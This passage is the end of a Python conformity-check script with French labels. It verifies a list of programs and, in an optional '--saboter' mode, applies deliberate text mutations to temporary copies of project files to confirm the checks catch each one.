    ⑩ EFFET — Fiche en tête. ⑪ TERMINAISON — Rend la main. [sort: non]
    """
    faux = tour(DEPOT)
    print("Z0 programmes tels quels : " + ("T0, V0 à V5, V7, P01 à P28, P30, P31, P33, P34, P36, E0 à E8, X0 à X13, Q1 à Q13, G5, L1 à L3, F0 à F14, A0 à A14, R1 à R8, V6, P29, G1 à G4 conformes" if not faux else
                                            "FAUX " + " | ".join(faux)))
    code = 1 if faux else 0
    choix = [a.split("=", 1)[1].split(",") for a in sys.argv[1:] if a.startswith("--saboter=")]
    if "--saboter" in sys.argv or choix:
        noms = [n for n in SABOTAGES if not choix or n in choix[0] or n.split("_")[0] in choix[0]]
        for nom in noms:
            d = tempfile.mkdtemp(prefix="relais_series_sab_")
            try:
                for f in (FABRICANT, TABLE, JOUEUR, RASSEMBLEUR, JOUEUR_D_EPREUVE):
                    os.makedirs(os.path.dirname(os.path.join(d, f)), exist_ok=True)
                    shutil.copyfile(os.path.join(DEPOT, f), os.path.join(d, f))
                for fichier, a, b in SABOTAGES[nom]:
                    t = open(os.path.join(d, fichier), encoding="utf-8").read()
                    if t.count(a) != 1:
                        print(f"{nom} NE S'APPLIQUE PLUS : texte cible trouvé {t.count(a)} fois dans {fichier}")
                        return 2
                    open(os.path.join(d, fichier), "w", encoding="utf-8").write(t.replace(a, b))
                f = tour(d)
            finally:
                shutil.rmtree(d, ignore_errors=True)
            print(f"{nom} {'mord' if f else 'NE MORD PAS'} : {f[:3]}")
            code |= 0 if f else 1
    print("VERDICT : tout est conforme" if code == 0 else "VERDICT : NON CONFORME")
    return code


if __name__ == "__main__":
    sys.exit(main())
